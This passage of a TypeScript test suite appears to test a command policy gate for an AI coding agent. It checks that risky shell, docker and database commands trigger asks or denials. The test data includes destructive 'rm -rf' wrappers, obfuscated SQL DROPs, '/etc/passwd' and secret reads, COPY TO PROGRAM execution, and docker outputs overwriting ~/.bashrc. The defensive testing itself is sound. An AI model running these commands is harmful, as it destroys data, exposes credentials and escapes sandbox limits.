          expect(res.hardBoundary, `expected hardBoundary=true for: ${cmd}`).toBe(true);
        }
      }

      const benignScript = join(ws, 'target.sh');
      writeFileSync(benignScript, 'echo safe\n', 'utf8');
      for (const sameCmd of [
        'socat -u - target.sh && sh target.sh',
        'ncat -o target.sh 1.2.3.4 80 && sh target.sh',
      ]) {
        const walked = walkShellCommand(sameCmd, { cwd: ws, readScripts: true });
        expect(
          walked.unreadReasons.some((u) => /modified earlier in the same command/i.test(u)),
          `expected same-command write unread for: ${sameCmd}; got ${JSON.stringify(walked.unreadReasons)}`,
        ).toBe(true);
      }
    });
  });

  test('container aliases, bake help-flag parsing, compose options, stack/kube mounts, and build output/cache paths enforce product-reach and run-by-itself rails', async () => {
    await withTempDirs(async (ws, fakeHome, gvHome) => {
      const gate = new PolicyGate();
      const gvLink = join(ws, 'gv_link');
      symlinkSync(gvHome, gvLink);
      const bashrcPath = join(fakeHome, '.bashrc');

      for (const reachCmd of [
        'docker buildx f -f evil.hcl',
        'docker buildx bake -f evil.hcl -- --help',
        'docker buildx bake -f -h',
        'docker buildx bake --file -h',
        'docker buildx bake --unknown-flag --help',
        'docker builder build ~',
        'docker builder build --build-context gv=/ .',
        'docker buildx b ~',
        'docker buildx b --build-context gv=/ .',
        'nerdctl builder build ~',
        'docker build --output=type=local,dest=~ .',
        'docker build -o type=local,dest=~ .',
        'docker build -o ~ .',
        'docker build -o~ .',
        'docker build -qo type=local,dest=~ .',
        'docker build --cache-from=type=local,src=~ .',
        'docker build --cache-to=type=local,dest=~ .',
        `docker buildx build -o type=local,dest=${gvLink} .`,
        `docker build --iidfile=${gvLink} .`,
        `docker build --metadata-file=${gvLink} .`,
        'docker-compose -H ps up',
        'docker-compose --host ps up',
        'docker-compose --context ps up',
        'docker-compose --unknown-opt ps',
        'podman-compose --podman-path=/bin/sh ps',
        'podman-compose --podman-args="--volume /:/host" ps',
        'docker stack deploy -c compose.yml mystack',
        'docker stack deploy -c -h mystack',
        'docker stack deploy -c compose.yml -- --help',
        'podman play kube pod.yaml',
        'podman kube play pod.yaml',
        'podman play kube -- --help',
      ]) {
        for (const mode of ['just-vibes', 'yolo'] as const) {
          const res = await gate.evaluate({
            sessionId: `s-cont-reach-${mode}`,
            workspaceRoot: ws,
            toolName: 'exec',
            riskClass: 'exec',
            summary: reachCmd,
            command: reachCmd,
            goodvibesHomes: [gvHome],
            mode,
          });
          expect(res.action, `expected ${mode} ask for: ${reachCmd}`).toBe('ask');
          if (res.action === 'ask') {
            expect(res.hardBoundary, `expected hardBoundary=true for: ${reachCmd}`).toBe(true);
          }
        }
      }

      for (const rbiCmd of [
        `docker build --output=type=local,dest=${bashrcPath} .`,
        `docker buildx build -o type=local,dest=${bashrcPath} .`,
        `docker buildx b -o ${bashrcPath} .`,
        `docker builder build --iidfile=${bashrcPath} .`,
        `nerdctl build --metadata-file=${bashrcPath} .`,
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-cont-rbi-jv',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: rbiCmd,
          command: rbiCmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected just-vibes ask for: ${rbiCmd}`).toBe('ask');
        if (res.action === 'ask') {
          expect(res.hardBoundary, `expected hardBoundary=true for: ${rbiCmd}`).toBe(true);
        }
      }

      const runScript = join(ws, 'run.sh');
      writeFileSync(runScript, 'echo safe\n', 'utf8');
      const walkedBuild = walkShellCommand('docker build -o type=local,dest=. . && ./run.sh', { cwd: ws, readScripts: true });
      expect(
        walkedBuild.unreadReasons.some((u) => /(?:modified earlier|opaque file write) in the same command/i.test(u)),
        `expected same-command write invalidation for docker build -o; got ${JSON.stringify(walkedBuild.unreadReasons)}`,
      ).toBe(true);
      const walkedIid = walkShellCommand('docker build --iidfile=run.sh . && ./run.sh', { cwd: ws, readScripts: true });
      expect(
        walkedIid.unreadReasons.some((u) => /modified earlier in the same command/i.test(u)),
        `expected exact-file same-command write invalidation for docker build --iidfile; got ${JSON.stringify(walkedIid.unreadReasons)}`,
      ).toBe(true);
      const sameCmdEval = await gate.evaluate({
        sessionId: 's-cont-same-cmd-eval',
        workspaceRoot: ws,
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'docker build -o type=local,dest=. . && ./run.sh',
        command: 'docker build -o type=local,dest=. . && ./run.sh',
        goodvibesHomes: [gvHome],
        mode: 'just-vibes',
      });
      expect(sameCmdEval.action).toBe('ask');

      for (const safeCmd of [
        'docker buildx bake --help',
        'docker buildx bake --version',
        'docker-compose --version',
        'docker compose -f compose.yml ps',
        'docker build -t myapp .',
        'docker stack deploy --help',
        'podman play kube --help',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-cont-benign',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: safeCmd,
          command: safeCmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected benign allow for: ${safeCmd}`).toBe('allow');
      }
    });
  });

  test('3-character unique GNU getopt_long wrapper commandFlags abbreviations enforce hard-deny never-run rails', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      for (const denyCmd of [
        `env --s "sh -c 'cd / && rm -rf .'"`,
        `env --s="sh -c 'cd / && rm -rf .'"`,
        'env --s "-C / rm -rf ."',
        'env --s="-C / rm -rf ."',
        'script -q /dev/null --c "cd / && rm -rf ."',
        'script -q /dev/null --c="cd / && rm -rf ."',
        'su root --c "cd / && rm -rf ."',
        'runuser -u root --c "cd / && rm -rf ."',
        'flock /tmp/lk --c "cd / && rm -rf ."',
      ]) {
        expect(gate.checkNeverRun(denyCmd, ws), `expected checkNeverRun match for: ${denyCmd}`).toBeDefined();
        const res = await gate.evaluate({
          sessionId: 's-wrapper-3char-deny',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: denyCmd,
          command: denyCmd,
          goodvibesHomes: [gvHome],
          mode: 'yolo',
        });
        expect(res.action, `expected hard deny in yolo for: ${denyCmd}`).toBe('deny');
      }
    });
  });

  test('nested SQL block comments, DuckDB -s/scans/exports/secrets, MySQL & psql meta/file/program I/O, and psql -v/--set fail closed', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      const nestedDropScript = join(ws, 'nested-drop.sql');
      writeFileSync(nestedDropScript, 'DROP /* a /* b */ c */ TABLE users;\n', 'utf8');

      // Nested block comments + psql CLI variable concatenation (just-vibes unrecoverable DB rail)
      for (const jvDbCmd of [
        'psql -c "DROP /* a /* b */ c */ TABLE users;"',
        'psql -c "DROP /* a /* b */ c */ DATABASE prod;"',
        'psql -c "DROP /* a /* b */ c */ SCHEMA public CASCADE;"',
        'psql -c "DELETE /* a /* b */ c */ FROM users;"',
        'duckdb -c "DROP /* a /* b */ c */ TABLE users;"',
        `psql -f ${nestedDropScript}`,
        'duckdb -s "DROP $T"',
        'psql -v a=DR -v b=OP -v c=TAB -v d=LE <<< ":a:b :c:d users;"',
        'psql --set=a=DR --set=b=OP <<< ":a:b TABLE users;"',
        'psql --variable=a=DR --variable=b=OP <<< ":a:b TABLE users;"',
        'psql -Xva=DR -Xvb=OP <<< ":a:b TABLE users;"',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-db-hardening-jv',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: jvDbCmd,
          command: jvDbCmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected just-vibes ask for: ${jvDbCmd}`).toBe('ask');
        if (res.action === 'ask') {
          expect(res.hardBoundary, `expected hardBoundary=true for: ${jvDbCmd}`).toBe(true);
        }
      }

      // Product-reach DB escapes enforced in BOTH just-vibes and yolo
      for (const reachDbCmd of [
        'duckdb -c "SELECT read_text /* a /* b */ c */ (\'/etc/passwd\')"',
        'duckdb -c "VACUUM /* a /* b */ c */ INTO \'/tmp/x\'"',
        'duckdb -c "SELECT main.read_text(\'/etc/passwd\')"',
        'duckdb -c "SELECT system.main.read_csv(\'/etc/passwd\')"',
        'duckdb -c "SELECT * FROM \'/etc/passwd\'"',
        'duckdb -c "SELECT * FROM t JOIN \'/etc/passwd\' ON true"',
        'duckdb -c "EXPORT DATABASE \'/tmp/dump\'"',
        'duckdb -c "IMPORT DATABASE \'/tmp/link\'"',
        'duckdb -c "CREATE PERSISTENT SECRET s (TYPE s3)"',
        'duckdb -c "SELECT read_json_objects(\'/tmp/link\')"',
        'duckdb -c "SELECT * FROM iceberg_scan(\'/tmp/link\')"',
        'duckdb -c "SELECT * FROM glob(\'/etc/*\')"',
        'duckdb -c "SELECT * FROM duckdb_secrets()"',
        'duckdb -s "SELECT $X"',
        'duckdb --s "SELECT $X"',
        "mysql <<< '\\Pcat'",
        "mysql <<< '\\Toutfile.txt'",
        "mysql <<< 'SELECT 1\\g system id'",
        "mysql <<< 'SELECT 1\\G pager id'",
        "mysql <<< 'SELECT 1\\g tee out.txt'",
        "mysql <<< 'SELECT 1\\g source /tmp/evil.sql'",
        "mysql <<< 'SELECT 1\\c system id'",
        'mysql -e "LOAD DATA LOCAL INFILE \'/tmp/x\' INTO TABLE t"',
        'mysql -e "SELECT 1 INTO OUTFILE \'/tmp/out\'"',
        'mysql -e "SELECT 1 INTO DUMPFILE \'/tmp/out\'"',
        'psql -c "COPY (SELECT 1) TO PROGRAM \'id\'"',
        'psql -c "COPY t FROM PROGRAM \'id\'"',
        'psql -c "SELECT pg_read_file(\'/etc/passwd\')"',
        'psql -c "SELECT pg_catalog.pg_read_file(\'/etc/passwd\')"',
        'psql -c "SELECT pg_ls_dir(\'/etc\')"',
        'psql -c "SELECT lo_import(\'/etc/passwd\')"',
        'psql -c "SELECT lo_export(1234, \'/tmp/out\')"',
        'psql -v fn=pg_read_file -c "SELECT :fn(\'/etc/passwd\')"',
      ]) {
        for (const mode of ['just-vibes', 'yolo'] as const) {
          const res = await gate.evaluate({
            sessionId: `s-db-hardening-reach-${mode}`,
            workspaceRoot: ws,
            toolName: 'exec',
            riskClass: 'exec',
            summary: reachDbCmd,
            command: reachDbCmd,
            goodvibesHomes: [gvHome],
            mode,
          });
          expect(res.action, `expected ${mode} ask for: ${reachDbCmd}`).toBe('ask');
          if (res.action === 'ask') {
            expect(res.hardBoundary, `expected hardBoundary=true for: ${reachDbCmd}`).toBe(true);
          }
        }
      }

      // Benign SQL positive controls
      for (const safeDbCmd of [
        'sqlite3 :memory: "SELECT 1;"',
        'duckdb -c "SELECT 1;"',
        'duckdb -c "SELECT * FROM users;"',
        'psql -c "SELECT 1;"',
        'psql -v ON_ERROR_STOP=1 -c "SELECT 1;"',
        'mysql -e "SELECT 1;"',
        'mysql -e "SELECT \'C:\\\\Program Files\';"',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-db-hardening-benign',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: safeDbCmd,
          command: safeDbCmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected benign allow for: ${safeDbCmd}`).toBe('allow');
      }
    });
  });

  test('locale-collation bracket globs and shopt -u globasciiranges / nocaseglob fail closed', async () => {
    expect(globCanMatchLeadingChar('[.-0]list', '@')).toBe(true);
    expect(globCanMatchLeadingChar('[!-,]list', '@')).toBe(true);
    expect(globCanMatchLeadingChar('[#-0]list', '@')).toBe(true);
    expect(globCanMatchLeadingChar('[A-z]list', '@')).toBe(true);
    expect(globCanMatchLeadingChar('[.-0]rf', '-')).toBe(true);
    expect(globCanMatchLeadingChar('[a-z]list', '@')).toBe(false);
    expect(globCanMatchLeadingChar('[a-z]*.ts', '-')).toBe(false);
    expect(globCanMatchLeadingChar('[0-9]*', '-')).toBe(false);
    expect(globCanMatchLeadingChar('[A-Z]*.ts', '+')).toBe(false);

    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      for (const cmd of [
        'export LC_ALL=en_US.UTF-8; shopt -u globasciiranges; 7z a out.7z [.-0]list',
        '7z a out.7z [.-0]list',
        '7z a out.7z [#-0]list',
        '7z a out.7z [A-z]list',
        'shopt -u globasciiranges; 7z a out.7z [a-z]list',
        'bash +O globasciiranges -c "7z a out.7z [a-z]list"',
        'shopt -s nocaseglob; ls [a-z]*.ts',
      ]) {
        for (const mode of ['just-vibes', 'yolo'] as const) {
          const res = await gate.evaluate({
            sessionId: `s-glob-locale-${mode}`,
            workspaceRoot: ws,
            toolName: 'exec',
            riskClass: 'exec',
            summary: cmd,
            command: cmd,
            goodvibesHomes: [gvHome],
            mode,
          });
          expect(res.action, `expected ${mode} ask for: ${cmd}`).toBe('ask');
        }
      }

      const benign = await gate.evaluate({
        sessionId: 's-glob-locale-benign',
        workspaceRoot: ws,
        toolName: 'exec',
        riskClass: 'exec',
        summary: '7z a out.7z [a-z]*.ts',
        command: '7z a out.7z [a-z]*.ts',
        goodvibesHomes: [gvHome],
        mode: 'just-vibes',
      });
      expect(benign.action).toBe('allow');
    });
  });
});
